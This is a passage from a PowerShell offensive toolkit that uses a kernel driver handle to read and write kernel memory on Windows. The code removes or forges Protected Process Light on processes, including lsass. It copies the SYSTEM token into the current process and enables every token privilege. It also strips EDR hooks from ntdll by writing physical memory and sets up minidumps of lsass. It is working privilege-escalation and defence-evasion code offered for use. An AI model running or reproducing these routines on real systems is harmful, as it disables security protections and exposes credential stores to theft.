    $signerNames = @('None','Authenticode','CodeGen','Antimalware','Lsa','Windows','WinTcb','WinSystem','App')
    $typeNames   = @('None','PPL','PP')

    [PSCustomObject]@{
        ProcessId        = $ProcessId
        EprocessAddress  = '0x{0:X16}' -f ([Int64]$eproc.EprocessAddress)
        ProtectionOffset = '0x{0:X}' -f $script:PsProtectionOffset
        ProtectionByte   = '0x{0:X2}' -f $protByte
        Signer           = if ($signerInt -lt $signerNames.Count) { $signerNames[$signerInt] } else { "Unknown ($signerInt)" }
        Type             = if ($typeInt -lt $typeNames.Count) { $typeNames[$typeInt] } else { "Unknown ($typeInt)" }
        SignerValue      = $signerInt
        TypeValue        = $typeInt
    }
}
function Set-ProcessProtection {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [ValidateSet('None','Authenticode','CodeGen','Antimalware','Lsa','Windows','WinTcb','WinSystem','App')]
        [string]$Signer = 'None',
        [ValidateSet('None','PPL','PP')]
        [string]$Type = 'None',
        [switch]$NoLog
    )
    Assert-KernelHandle $Handle
    if ($ProcessId -le 4) { throw "Cannot modify System/Idle process protection." }

    if ($script:PsProtectionOffset -eq 0) { Find-PsProtectionOffset }

    $signerInt = switch ($Signer) {
        'Authenticode' { 1 } 'CodeGen' { 2 } 'Antimalware' { 3 }
        'Lsa' { 4 } 'Windows' { 5 } 'WinTcb' { 6 }
        'WinSystem' { 7 } 'App' { 8 } default { 0 }
    }
    $typeInt = switch ($Type) { 'PPL' { 1 } 'PP' { 2 } default { 0 } }

    $eproc = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId
    if (-not $eproc.Status.Success) { throw "Failed to get EPROCESS for PID $ProcessId : 0x$($eproc.Status.NTSTATUS)" }

    $protAddr = [Int64]$eproc.EprocessAddress + $script:PsProtectionOffset

    $readResult = Read-KernelVaToUserAlloc -Handle $Handle -TargetVA $protAddr -Size 1
    if (-not $readResult.Status.Success) { throw "Failed to read PS_PROTECTION: 0x$($readResult.Status.NTSTATUS)" }

    $origByte = 0
    try { $origByte = [Marshal]::ReadByte([IntPtr]$readResult.AllocatedUserPtr) }
    finally { Release-IntPtr ([IntPtr]$readResult.AllocatedUserPtr) -Method NtHandle }

    $newByte = [byte](($signerInt -shl 4) -bor $typeInt)

    if (!$NoLog.IsPresent) {
      Write-Host ("Setting protection for PID {0} at 0x{1:X16} : 0x{2:X2} -> 0x{3:X2}" -f `
        $ProcessId, ([Int64]$protAddr), $origByte, $newByte) -ForegroundColor Cyan
    }

    $writeResult = Write-KernelVaMemory -Handle $Handle -TargetVA $protAddr -Bytes @($newByte)

    if (!$NoLog.IsPresent) {
        if ($writeResult.Status.Success) {
            Write-Host "Protection updated successfully." -ForegroundColor Green
        } else {
            Write-Host "Write failed: 0x$($writeResult.Status.NTSTATUS)" -ForegroundColor Red
        }
    }

    [PSCustomObject]@{
        ProcessId        = $ProcessId
        EprocessAddress  = '0x{0:X16}' -f ([Int64]$eproc.EprocessAddress)
        ProtectionOffset = '0x{0:X}' -f $script:PsProtectionOffset
        OriginalByte     = '0x{0:X2}' -f $origByte
        NewByte          = '0x{0:X2}' -f $newByte
        Signer           = $Signer
        Type             = $Type
        Status           = $writeResult.Status.Success
    }
}

# Token
function Set-ProcessToken {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Int32]$SourcePid = 4,
        [Int32]$TargetPid = $PID
    )

    $Eproc       = (Get-ProcessEprocess -Handle $Handle -ProcessId $TargetPid).EprocessAddress
    $Token       = (Get-EprocessInfo -Handle $Handle -ProcessId $SourcePid).Token
    $tokenOffset = if ([Environment]::OSVersion.Version.Build -ge 26100) { 0x248 } else { 0x4B8 }
    $tokenInt    = [Convert]::ToInt64($Token, 16) -bor 0xF
    $tokenBytes  = [BitConverter]::GetBytes($tokenInt)

    $Results = Write-KernelVaMemory -Handle $Handle -TargetVA ($Eproc + $tokenOffset) -Bytes $tokenBytes
    $Results.Status.Success
}
function Set-ProcessPrivileges {
    param(
        [Parameter(Mandatory)]
        [Int64]$Handle,

        [Parameter(Mandatory)]
        [int]$ProcessId,

        [ValidateSet('List','EnableAll','DisableAll','Enable','Disable','Default')]
        [string]$Action = 'List',

        [string]$PrivilegeName,
        [switch]$Offline
    )
    $privNames = @{}
    if ($Offline.IsPresent) {
        $privNames = @{
            2  = 'SeCreateTokenPrivilege';            3  = 'SeAssignPrimaryTokenPrivilege'
            4  = 'SeLockMemoryPrivilege';             5  = 'SeIncreaseQuotaPrivilege'
            6  = 'SeMachineAccountPrivilege';         7  = 'SeTcbPrivilege'
            8  = 'SeSecurityPrivilege';               9  = 'SeTakeOwnershipPrivilege'
            10 = 'SeLoadDriverPrivilege';             11 = 'SeSystemProfilePrivilege'
            12 = 'SeSystemtimePrivilege';             13 = 'SeProfileSingleProcessPrivilege'
            14 = 'SeIncreaseBasePriorityPrivilege';   15 = 'SeCreatePagefilePrivilege'
            16 = 'SeCreatePermanentPrivilege';        17 = 'SeBackupPrivilege'
            18 = 'SeRestorePrivilege';                19 = 'SeShutdownPrivilege'
            20 = 'SeDebugPrivilege';                  21 = 'SeAuditPrivilege'
            22 = 'SeSystemEnvironmentPrivilege';      23 = 'SeChangeNotifyPrivilege'
            24 = 'SeRemoteShutdownPrivilege';         25 = 'SeUndockPrivilege'
            26 = 'SeSyncAgentPrivilege';              27 = 'SeEnableDelegationPrivilege'
            28 = 'SeManageVolumePrivilege';           29 = 'SeImpersonatePrivilege'
            30 = 'SeCreateGlobalPrivilege';           31 = 'SeTrustedCredManAccessPrivilege'
            32 = 'SeRelabelPrivilege';                33 = 'SeIncreaseWorkingSetPrivilege'
            34 = 'SeTimeZonePrivilege';               35 = 'SeCreateSymbolicLinkPrivilege'
            36 = 'SeDelegateSessionUserImpersonatePrivilege'
        }
    }
    else {
        Scan-PrivilegesTables -Handle ([IntPtr]$Handle) -IncludeWideNames |
            ForEach-Object { $privNames[[Int32]$_.LuidLow] = $_.Name }
    }

    # --- resolve offsets from PDB ---
    $tokenOffset = [Convert]::ToInt64(
        (Resolve-StructInfo -TypeName '_EPROCESS' -NoLog |
         Where-Object Name -eq 'Token' |
         Select-Object -ExpandProperty Offset), 16)

    $privBase = [Convert]::ToInt64(
        (Resolve-StructInfo -TypeName '_TOKEN' -NoLog |
         Where-Object Name -eq 'Privileges' |
         Select-Object -ExpandProperty Offset), 16)

    $privFields = Resolve-StructInfo -TypeName '_SEP_TOKEN_PRIVILEGES' -NoLog
    $offPresent = $privBase + [Convert]::ToInt64(($privFields | Where-Object Name -eq 'Present'          | Select-Object -ExpandProperty Offset), 16)
    $offEnabled = $privBase + [Convert]::ToInt64(($privFields | Where-Object Name -eq 'Enabled'          | Select-Object -ExpandProperty Offset), 16)
    $offDefault = $privBase + [Convert]::ToInt64(($privFields | Where-Object Name -eq 'EnabledByDefault' | Select-Object -ExpandProperty Offset), 16)

    # --- resolve EPROCESS from PID ---
    $eprocVA = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId |
               Select-Object -ExpandProperty EprocessAddress

    if (-not $eprocVA) { Write-Error "Failed to resolve EPROCESS for PID $ProcessId"; return }

    # --- resolve Token VA ---
    $tokenRaw = Invoke-VARead -Handle $Handle -VA ([Int64]$eprocVA + $tokenOffset) -AsLong
    $tokenVA  = $tokenRaw -band ([Int64]0xFFFFFFFFFFFFFFF0)

    $eprocHex = '{0:X16}' -f [BitConverter]::ToUInt64([BitConverter]::GetBytes([Int64]$eprocVA), 0)
    $tokenHex = '{0:X16}' -f [BitConverter]::ToUInt64([BitConverter]::GetBytes([Int64]$tokenVA), 0)

    #Write-Host "EPROCESS : 0x$eprocHex" -ForegroundColor Cyan
    #Write-Host "Token    : 0x$tokenHex"  -ForegroundColor Cyan
    #Write-Host "Offsets  : Token=0x$('{0:X}' -f $tokenOffset)  Present=0x$('{0:X}' -f $offPresent)  Enabled=0x$('{0:X}' -f $offEnabled)" -ForegroundColor DarkGray

    # --- read current privilege masks ---
    $present = Invoke-VARead -Handle $Handle -VA ($tokenVA + $offPresent) -AsLong
    $enabled = Invoke-VARead -Handle $Handle -VA ($tokenVA + $offEnabled) -AsLong
    $default = Invoke-VARead -Handle $Handle -VA ($tokenVA + $offDefault) -AsLong

    switch ($Action) {

        'EnableAll' {
            $bytes = [BitConverter]::GetBytes([Int64](-1))  # 0xFFFFFFFFFFFFFFFF
            Write-KernelVaMemory -Handle $Handle -TargetVA ([Int64]($tokenVA + $offEnabled)) -Bytes $bytes | Out-Null
            Write-Host "[+] All privileges ENABLED" -ForegroundColor Green
            $enabled = [Int64](Invoke-VARead -Handle $Handle -VA ($tokenVA + $offEnabled) -AsLong)
        }

        'DisableAll' {
            $bytes = [BitConverter]::GetBytes([Int64]0)
            Write-KernelVaMemory -Handle $Handle -TargetVA ([Int64]($tokenVA + $offEnabled)) -Bytes $bytes | Out-Null
            Write-Host "[-] All privileges DISABLED" -ForegroundColor Yellow
            $enabled = [Int64](Invoke-VARead -Handle $Handle -VA ($tokenVA + $offEnabled) -AsLong)
        }

        'Enable' {
            if (-not $PrivilegeName) { Write-Error "-PrivilegeName required"; return }
            $bit = ($privNames.GetEnumerator() |
                Where-Object { $_.Value -eq $PrivilegeName } |
                Select-Object -ExpandProperty Key -First 1)
            if ($null -eq $bit) { Write-Error "Unknown: $PrivilegeName"; return }
            $mask = [UInt64]1 -shl $bit

            # set Present bit
            $present = $present -bor $mask
            $bytes = [BitConverter]::GetBytes([Int64]$present)
            Write-KernelVaMemory -Handle $Handle -TargetVA ([Int64]($tokenVA + $offPresent)) -Bytes $bytes | Out-Null

            # set Enabled bit
            $enabled = $enabled -bor $mask
            $bytes = [BitConverter]::GetBytes([Int64]$enabled)
            Write-KernelVaMemory -Handle $Handle -TargetVA ([Int64]($tokenVA + $offEnabled)) -Bytes $bytes | Out-Null

            Write-Host "[+] $PrivilegeName ENABLED (bit $bit)" -ForegroundColor Green
            $present = [Int64](Invoke-VARead -Handle $Handle -VA ($tokenVA + $offPresent) -AsLong)
            $enabled = [Int64](Invoke-VARead -Handle $Handle -VA ($tokenVA + $offEnabled) -AsLong)
        }

        'Disable' {
            if (-not $PrivilegeName) { Write-Error "-PrivilegeName required"; return }
            $bit = 2..36 | Where-Object { $privNames[$_] -eq $PrivilegeName }
            if ($null -eq $bit) { Write-Error "Unknown: $PrivilegeName"; return }
            $enabled = $enabled -band (-bnot ([UInt64]1 -shl $bit))
            $bytes = [BitConverter]::GetBytes([Int64]$enabled)
            Write-KernelVaMemory -Handle $Handle -TargetVA ([Int64]($tokenVA + $offEnabled)) -Bytes $bytes | Out-Null
            Write-Host "[-] $PrivilegeName DISABLED (bit $bit)" -ForegroundColor Yellow
            $enabled = [Int64](Invoke-VARead -Handle $Handle -VA ($tokenVA + $offEnabled) -AsLong)
        }

        'Default' {
            $bytes = [BitConverter]::GetBytes([Int64]$default)
            Write-KernelVaMemory -Handle $Handle -TargetVA ([Int64]($tokenVA + $offEnabled)) -Bytes $bytes | Out-Null
            Write-Host "[*] Privileges reset to DEFAULT" -ForegroundColor Cyan
            $enabled = [Int64](Invoke-VARead -Handle $Handle -VA ($tokenVA + $offEnabled) -AsLong)
        }
    }

    # --- output table ---
    $RetObj = for ($bit = 2; $bit -le 36; $bit++) {
        if (-not $privNames.ContainsKey($bit)) { continue }
        $mask = [UInt64]1 -shl $bit
        [PSCustomObject]@{
            Bit       = $bit
            Privilege = $privNames[$bit]
            Present   = ($present -band $mask) -ne 0
            State     = if (($enabled -band $mask) -ne 0) { 'Enabled' } else { 'Disabled' }
            Default   = ($default -band $mask) -ne 0
        }
    }
    return $RetObj
}
function Scan-PrivilegesTables {
    [CmdletBinding()]
    [OutputType([PSCustomObject[]])]
    param(
        [Parameter(Mandatory)]
        [ValidateNotNull()]
        [IntPtr] $Handle,

        [Int64] $LsasrvBase = 0,

        [ValidateNotNullOrEmpty()]
        [string] $BinaryPath = 'C:\Windows\System32\lsasrv.dll',

        [ValidateNotNullOrEmpty()]
        [string] $PrimarySymbol = 'AdtpKnownPrivilege',

        [ValidateNotNullOrEmpty()]
        [string] $FallbackSymbol = 'LsapKnownPrivilege',

        [ValidateRange(1, 512)]
        [int] $EntryCount = 35,

        [ValidateNotNullOrEmpty()]
        [string] $RestoreSigner = 'Lsa',

        [ValidateNotNullOrEmpty()]
        [string] $RestoreType = 'PP',

        [switch] $IncludeWideNames
    )

    # 1. PID is fine; skip $proc.Modules (blocked on PPL)
    $proc = Get-Process -Name 'lsass' -ErrorAction Stop | Select-Object -First 1
    if (-not $proc) {
        throw 'lsass process not found.'
    }
    $procId = [int]$proc.Id

    # Resolve RVA from PDB/binary (no process handle needed)
    $rva = $null
    $resolvedName = $PrimarySymbol
    foreach ($sym in @($PrimarySymbol, $FallbackSymbol)) {
        try {
            $val = [Int64](Resolve-SymbolRva -BinaryPath $BinaryPath -FunctionName $sym)
            if ($val -gt 0) {
                $rva = $val
                $resolvedName = $sym
                break
            }
        }
        catch {
            Write-Verbose "Symbol '$sym' did not resolve: $($_.Exception.Message)"
        }
    }

    if ($null -eq $rva) {
        throw "Could not resolve RVA for '$PrimarySymbol' or '$FallbackSymbol'."
    }

    # 2. Guarded unlock + privilege elevation + base lookup (if not passed) + memory read
    $stride       = 0x18
    $span         = $EntryCount * $stride
    $procUnlocked = $false
    $privsEnabled = $false
    $res          = $null
    $baseVa       = $LsasrvBase
    $sw           = [System.Diagnostics.Stopwatch]::New()

    try {
        Set-ProcessProtection -Handle $Handle -ProcessId $procId -Signer None -Type None -NoLog | Out-Null
        $procUnlocked = $true

        #Get-TokenPrivileges -Handle $Handle -ProcessId $PID -Action EnableAll | Out-Null
        #$privsEnabled = $true

        if ($baseVa -le 0) {
            # Replace with your driver's module-base helper if you have one;
            # once unlocked, .Modules may succeed or still fail depending on handle rights.
            $lsaMod = (Get-Process -Id $procId -ErrorAction Stop).Modules |
                Where-Object { $_.ModuleName -eq 'lsasrv.dll' } |
                Select-Object -First 1
            if (-not $lsaMod) {
                throw "Unable to resolve lsasrv.dll base for PID $procId; pass -LsasrvBase."
            }
            $baseVa = [Int64]$lsaMod.BaseAddress
        }

        $countRva = Resolve-SymbolRva -BinaryPath $BinaryPath -FunctionName LsapWellKnownPrivilegeCount
        if ($countRva -ne $null) {
            $targetVa = $baseVa + $countRva
            $countRet = Read-ProcessMemory -Handle $Handle -ProcessId $procId -TargetAddress $targetVa -Size 4 | select -ExpandProperty Bytes
            try {
              $Count = [System.BitConverter]::ToInt32($countRet, 0)
            } catch {}
            if ($Count -ne $null) {
              $span = $Count * $stride
            }
        }

        $targetVa = $baseVa + $rva

        $sw.Start()
        $res = Read-ProcessMemory -Handle $Handle -ProcessId $procId -TargetAddress $targetVa -Size $span
        $sw.Stop()
    }
    catch {
        if ($sw.IsRunning) { $sw.Stop() }
        throw "Failed during unlock/read for PID ${procId}: $($_.Exception.Message)"
    }
    finally {
        if ($procUnlocked) {
            try {
                Set-ProcessProtection -Handle $Handle -ProcessId $procId -Signer $RestoreSigner -Type $RestoreType -NoLog | Out-Null
            }
            catch {
                Write-Warning "Failed to restore protection on PID ${procId}: $($_.Exception.Message)"
            }
        }

        if ($privsEnabled) {
            try {
                Get-TokenPrivileges -Handle $Handle -ProcessId $PID -Action Default | Out-Null
            }
            catch {
                Write-Warning "Failed to restore token privileges on PID ${PID}: $($_.Exception.Message)"
            }
        }
    }

    if (-not $res -or -not $res.Status.Success -or -not $res.Bytes) {
        $ntStatus = if ($res) { $res.Status.NTSTATUS } else { 'n/a' }
        throw "Read-ProcessMemory failed at $resolvedName (RVA 0x$($rva.ToString('X')), NTSTATUS: $ntStatus)."
    }

    $buf = [byte[]]$res.Bytes
    $elapsedSec = $sw.Elapsed.TotalSeconds
    $mbPerSec = if ($elapsedSec -gt 0) { ($buf.Length / 1MB) / $elapsedSec } else { 0.0 }
    Write-Verbose ("{0} @ 0x{1:X}: {2} bytes in {3:N3}s ({4:N2} MB/s)" -f $resolvedName, $rva, $buf.Length, $elapsedSec, $mbPerSec)

    $slotCount = [Math]::Floor($buf.Length / $stride)
    for ($i = 0; $i -lt $slotCount; $i++) {
        $off     = $i * $stride
        $len     = [BitConverter]::ToUInt16($buf, $off)
        $maxLen  = [BitConverter]::ToUInt16($buf, $off + 2)
        $strVa   = [BitConverter]::ToInt64($buf, $off + 8)
        $luidLow = [BitConverter]::ToUInt32($buf, $off + 16)
        $luidHi  = [BitConverter]::ToUInt32($buf, $off + 20)

        $name = $null
        if ($IncludeWideNames -and $len -gt 0 -and $len -le 256 -and $strVa -gt 0) {
            $strRes = Read-ProcessMemory -Handle $Handle -ProcessId $procId -TargetAddress $strVa -Size $len
            if ($strRes -and $strRes.Status.Success -and $strRes.Bytes) {
                $name = [System.Text.Encoding]::Unicode.GetString([byte[]]$strRes.Bytes).TrimEnd("`0")
            }
        }

        [PSCustomObject]@{
            Symbol   = $resolvedName
            Rva      = '0x{0:X}' -f ($rva + $off)
            Index    = $i
            Length   = $len
            MaxLen   = $maxLen
            StrVa    = '0x{0:X}' -f $strVa
            LuidLow  = $luidLow
            LuidHigh = $luidHi
            Name     = $name
        }
    }
}

# UnHook
function Invoke-UnhookProcess {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory=$false)]
        [IntPtr]$Handle,

        [Parameter(Mandatory=$false)]
        [int]$ProcessId = $PID,

        [Parameter(Mandatory=$false)]
        [string[]]$FunctionList,

        [Parameter(Mandatory=$false)]
        [switch]$ScanOnly
    )

    $defaultFunctions = @(
        # --- Process ---
        'NtOpenProcess'
        'NtCreateProcess'
        'NtCreateProcessEx'
        'NtSuspendProcess'
        'NtResumeProcess'
        'NtTerminateProcess'
        'NtQueryInformationProcess'
        'NtSetInformationProcess'
        'NtGetNextProcess'

        # --- Thread ---
        'NtOpenThread'
        'NtCreateThread'
        'NtCreateThreadEx'
        'NtSuspendThread'
        'NtResumeThread'
        'NtTerminateThread'
        'NtSetContextThread'
        'NtGetContextThread'
        'NtQueryInformationThread'
        'NtSetInformationThread'
        'NtAlertResumeThread'

        # --- Memory ---
        'NtAllocateVirtualMemory'
        'NtFreeVirtualMemory'
        'NtReadVirtualMemory'
        'NtWriteVirtualMemory'
        'NtProtectVirtualMemory'
        'NtQueryVirtualMemory'
        'NtAllocateVirtualMemoryEx'
        'NtLockVirtualMemory'
        'NtUnlockVirtualMemory'

        # --- Section / Mapping ---
        'NtCreateSection'
        'NtOpenSection'
        'NtMapViewOfSection'
        'NtUnmapViewOfSection'
        'NtExtendSection'
        'NtMapViewOfSectionEx'
        'NtUnmapViewOfSectionEx'

        # --- File / IO ---
        'NtCreateFile'
        'NtOpenFile'
        'NtReadFile'
        'NtWriteFile'
        'NtDeleteFile'
        'NtSetInformationFile'
        'NtQueryInformationFile'
        'NtQueryDirectoryFile'
        'NtQueryDirectoryFileEx'
        'NtDeviceIoControlFile'
        'NtFsControlFile'
        'NtCreateNamedPipeFile'
        'NtCreateMailslotFile'

        # --- Registry ---
        'NtCreateKey'
        'NtOpenKey'
        'NtOpenKeyEx'
        'NtSetValueKey'
        'NtDeleteKey'
        'NtDeleteValueKey'
        'NtQueryKey'
        'NtQueryValueKey'
        'NtEnumerateKey'
        'NtEnumerateValueKey'
        'NtRenameKey'
        'NtSaveKey'
        'NtRestoreKey'
        'NtLoadKey'
        'NtUnloadKey'
        'NtCreateKeyTransacted'
        'NtOpenKeyTransacted'

        # --- APC / Injection ---
        'NtQueueApcThread'
        'NtQueueApcThreadEx'
        'NtQueueApcThreadEx2'

        # --- Token / Security ---
        'NtOpenProcessToken'
        'NtOpenProcessTokenEx'
        'NtOpenThreadToken'
        'NtOpenThreadTokenEx'
        'NtDuplicateToken'
        'NtSetInformationToken'
        'NtAdjustPrivilegesToken'
        'NtAdjustGroupsToken'
        'NtFilterToken'
        'NtImpersonateAnonymousToken'
        'NtCreateToken'

        # --- Object / Handle ---
        'NtDuplicateObject'
        'NtClose'
        'NtQueryObject'
        'NtSetInformationObject'
        'NtWaitForSingleObject'
        'NtWaitForMultipleObjects'
        'NtSignalAndWaitForSingleObject'

        # --- System Info ---
        'NtQuerySystemInformation'
        'NtQuerySystemInformationEx'
        'NtSetSystemInformation'
        'NtSystemDebugControl'

        # --- Debug ---
        'NtDebugActiveProcess'
        'NtRemoveProcessDebug'
        'NtCreateDebugObject'
        'NtDebugContinue'
        'NtWaitForDebugEvent'
        'NtSetInformationDebugObject'

        # --- LPC / ALPC ---
        'NtConnectPort'
        'NtAlpcConnectPort'
        'NtAlpcSendWaitReceivePort'
        'NtAlpcCreatePort'
        'NtSecureConnectPort'
        'NtCreatePort'
        'NtRequestWaitReplyPort'

        # --- Job ---
        'NtCreateJobObject'
        'NtOpenJobObject'
        'NtAssignProcessToJobObject'
        'NtTerminateJobObject'

        # --- Event / Semaphore / Mutant ---
        'NtCreateEvent'
        'NtCreateMutant'
        'NtCreateSemaphore'
        'NtOpenEvent'
        'NtOpenMutant'
        'NtOpenSemaphore'
        'NtReleaseMutant'
        'NtReleaseSemaphore'
        'NtSetEvent'

        # --- Timer ---
        'NtCreateTimer'
        'NtSetTimer'
        'NtCreateTimer2'
        'NtSetTimer2'

        # --- Transaction ---
        'NtCreateTransaction'
        'NtCommitTransaction'
        'NtRollbackTransaction'

        # --- Misc privileged ---
        'NtLoadDriver'
        'NtUnloadDriver'
        'NtRaiseHardError'
        'NtShutdownSystem'
        'NtSetSystemPowerState'
        'NtTraceEvent'
        'NtTraceControl'
        'NtContinue'
    )

    $targets       = if ($FunctionList) { $FunctionList } else { $defaultFunctions }
    $ownHandle     = $false
    $hookedCount   = 0
    $restoredCount = 0
    $failedCount   = 0
    $skippedCount  = 0
    $results       = @()

    if (-not $PSBoundParameters.ContainsKey('Handle') -or $Handle -eq [IntPtr]::Zero) {
        $Handle    = Get-DriverHandle KernelHelper -LoadService
        $ownHandle = $true
    }

    try {
        Set-ProcessProtection -Handle $Handle -ProcessId $ProcessId -Signer WinTcb -Type PP -NoLog | Out-Null
        $proc      = [System.Diagnostics.Process]::GetProcessById($ProcessId)
        $ntdllMod  = $proc.Modules | Where-Object ModuleName -eq 'ntdll.dll'
        if (-not $ntdllMod) { throw "ntdll.dll not found in PID $ProcessId" }
        $ntdllBase = [int64]$ntdllMod.BaseAddress

        Write-Host
        Write-Host "  Unhook Process - PID $ProcessId | $($targets.Count) functions | Mode: $(if($ScanOnly){'Scan'} else{'Patch'})"
        Write-Host "  $('-' * 65)"

        foreach ($fn in $targets) {
            # Resolve clean bytes from disk - skip if function doesn't exist on this OS version
            try {
                $clean = Resolve-ExportAddress -DllName ntdll.dll -FunctionName $fn
            }
            catch {
                $skippedCount++
                continue
            }

            $inMemoryVa = $ntdllBase + $clean.RVA
            $liveBytes  = Read-ProcessMemory -Handle $Handle -ProcessId $ProcessId -TargetAddress $inMemoryVa -Size $clean.Bytes.Count

            # Compare disk vs memory
            $diffCount = 0
            for ($i = 0; $i -lt $clean.Bytes.Count; $i++) {
                if ($clean.Bytes[$i] -ne $liveBytes.Bytes[$i]) { $diffCount++ }
            }

            if ($diffCount -gt 0) {
                $hookedCount++

                if ($ScanOnly) {
                    $hookPreview = ($liveBytes.Bytes[0..11] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                    Write-Host ("  [!] {0,-36} HOOKED  ({1} bytes)  [{2}]" -f $fn, $diffCount, $hookPreview)

                    $results += [PSCustomObject]@{
                        Function    = $fn
                        Hooked      = $true
                        DiffBytes   = $diffCount
                        VA          = '0x{0:X}' -f $inMemoryVa
                        Restored    = $false
                        HookBytes   = ($liveBytes.Bytes[0..($clean.Bytes.Count - 1)])
                        CleanBytes  = $clean.Bytes
                    }

                } else {

                    $PA     = Resolve-PageTableWalk -Handle $Handle -VA64 $inMemoryVa -ProcessID $ProcessId | Select -ExpandProperty PhysicalAddress
                    $result = Write-PhysicalMemory -Handle $Handle -PhysicalAddress $PA -Bytes $clean.Bytes -CacheType Cached
                    $ok     = $result.Status.NTSTATUS -eq "0x00000000"

                    if ($ok) {
                        $restoredCount++
                        Write-Host ("  [+] {0,-36} restored ({1} bytes)" -f $fn, $diffCount)
                    }
                    else {
                        $failedCount++
                        Write-Host ("  [-] {0,-36} FAILED   (0x{1})" -f $fn, $result.Status.NTSTATUS)
                    }

                    $results += [PSCustomObject]@{
                        Function    = $fn
                        Hooked      = $true
                        DiffBytes   = $diffCount
                        VA          = '0x{0:X}' -f $inMemoryVa
                        Restored    = $ok
                        HookBytes   = ($liveBytes.Bytes[0..($clean.Bytes.Count - 1)])
                        CleanBytes  = $clean.Bytes
                    }
                }
            }
        }

        # Summary
        $checkedCount = $targets.Count - $skippedCount
        Write-Host "  $('-' * 65)"
        if ($ScanOnly) {
            Write-Host "  Scan: $hookedCount hooked / $checkedCount checked ($skippedCount not exported)"
        }
        else {
            Write-Host "  Done: $restoredCount restored | $failedCount failed | $($checkedCount - $hookedCount) clean | $skippedCount skipped"
        }
        Write-Host

        # Display table
        if ($results.Count -gt 0) {
            $results | Format-Table @(
                @{L='Function';   E={$_.Function}}
                @{L='Diff';       E={$_.DiffBytes}; A='Right'}
                @{L='VA';         E={$_.VA}}
                @{L='Status';     E={if($_.Restored){'Restored'} else{'FAILED'}}}
                @{L='Hook Bytes'; E={($_.HookBytes[0..7] | ForEach-Object {'{0:X2}' -f $_}) -join ' '}}
            ) -AutoSize
        }
    }
    finally {
        Set-ProcessProtection -Handle $Handle -ProcessId $ProcessId -Signer None -Type None -NoLog | Out-Null
        if ($ownHandle) {
            Release-IntPtr $Handle -Method NtHandle
        }
    }
}

#Dump->PE
function Resolve-ProcessDump {
<#
.SYNOPSIS
    Extracts a module from a minidump and reconstructs it as a PE file with resolved imports for IDA Pro.

.DESCRIPTION
    Dumps a process via MiniDumpWriteDump (using KHNtApi from KernelHelper.ps1), then parses the
    minidump to extract a module image, patches section headers for memory layout, builds an export
    map from all loaded modules, performs heuristic IAT scanning, and writes a .nimport section so
    IDA Pro can resolve import names.

    Requires KHNtApi (from KernelHelper.ps1) to be loaded in the current session for OpenProcess,
    MiniDumpWriteDump, and CloseHandle.

.PARAMETER ProcessName
    Name of the process to dump (without .exe). Mutually exclusive with -DumpPath.

.PARAMETER ProcessId
    PID of the process to dump. Mutually exclusive with -DumpPath and -ProcessName.

.PARAMETER DumpPath
    Path to an existing minidump file. Skips the dump step. Mutually exclusive with -ProcessName/-ProcessId.

.PARAMETER OutPath
    Output PE file path. When -DumpAll is used, this is the output directory (created if needed).

.PARAMETER ModuleName
    Name of the module to extract (e.g. 'lsasrv.dll'). If omitted, extracts the main executable.
    Ignored when -DumpAll is used.

.PARAMETER DumpAll
    Extract ALL user-mode modules from the process. Each module is saved as
    <shortname>_unpacked.<ext> in the -OutPath directory.

.EXAMPLE
    ConvertFrom-Minidump -ProcessName lsass -OutPath C:\out\lsasrv.dll -ModuleName lsasrv.dll

.EXAMPLE
    ConvertFrom-Minidump -DumpPath C:\dumps\lsass.dmp -OutPath C:\out\lsass.exe

.EXAMPLE
    ConvertFrom-Minidump -ProcessName lsass -OutPath C:\out\lsass_modules -DumpAll
#>
    [CmdletBinding(DefaultParameterSetName = 'ByName')]
    param(
        [Parameter(Mandatory, ParameterSetName = 'ByName', Position = 0)]
        [string]$ProcessName,

        [Parameter(Mandatory, ParameterSetName = 'ByPid')]
        [int]$ProcessId,

        [Parameter(Mandatory, ParameterSetName = 'ByDump')]
        [string]$DumpPath,

        [Parameter(Mandatory)]
        [string]$OutPath,

        [string]$ModuleName,

        [switch]$DumpAll
    )

    # --- Resolve KHNtApi from caller scope ---
    if (-not $KHNtApi) {
        $KHNtApi = Get-Variable -Name KHNtApi -Scope 1 -ValueOnly -ErrorAction SilentlyContinue
    }
    if (-not $KHNtApi) { throw 'KHNtApi not found. Load KernelHelper.ps1 first.' }

    # --- Compile IAT scanner (once per session) ---
    if (-not ([System.Management.Automation.PSTypeName]'IatScanner').Type) {
        Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;

public class IatScanner {
    public static List<Tuple<int, List<Tuple<ulong, int>>>> Scan(
        byte[] image, HashSet<ulong> exportVAs, int[] secVAs, int[] secVSizes, int numSec, bool is64)
    {
        int ptrSz = is64 ? 8 : 4;
        var blocks = new List<Tuple<int, List<Tuple<ulong, int>>>>();

        for (int s = 0; s < numSec; s++) {
            int secVA  = secVAs[s];
            int secVSz = secVSizes[s];
            var cur = new List<Tuple<ulong, int>>();
            int blkStart = -1;
            int misses = 0;

            for (int off = 0; off <= secVSz - ptrSz; off += ptrSz) {
                int rva = secVA + off;
                if (rva + ptrSz > image.Length) break;

                ulong val = is64
                    ? BitConverter.ToUInt64(image, rva)
                    : BitConverter.ToUInt32(image, rva);

                if (exportVAs.Contains(val)) {
                    if (blkStart < 0) blkStart = rva;
                    misses = 0;
                    cur.Add(Tuple.Create(val, rva));
                } else if (val == 0 && cur.Count > 0) {
                    if (cur.Count >= 2) blocks.Add(Tuple.Create(blkStart, cur));
                    cur = new List<Tuple<ulong, int>>();
                    blkStart = -1; misses = 0;
                } else {
                    misses++;
                    if (misses > 1 && cur.Count > 0) {
                        if (cur.Count >= 2) blocks.Add(Tuple.Create(blkStart, cur));
                        cur = new List<Tuple<ulong, int>>();
                        blkStart = -1; misses = 0;
                    }
                }
            }
            if (cur.Count >= 2) blocks.Add(Tuple.Create(blkStart, cur));
        }
        return blocks;
    }
}
'@
    }

    # =============================================
    #  STEP 1 — Create or load minidump
    # =============================================

    $tempDmp = $null

    if ($PSCmdlet.ParameterSetName -ne 'ByDump') {
        # Resolve PID
        if ($PSCmdlet.ParameterSetName -eq 'ByName') {
            $proc = Get-Process -Name $ProcessName -ErrorAction Stop | Select-Object -First 1
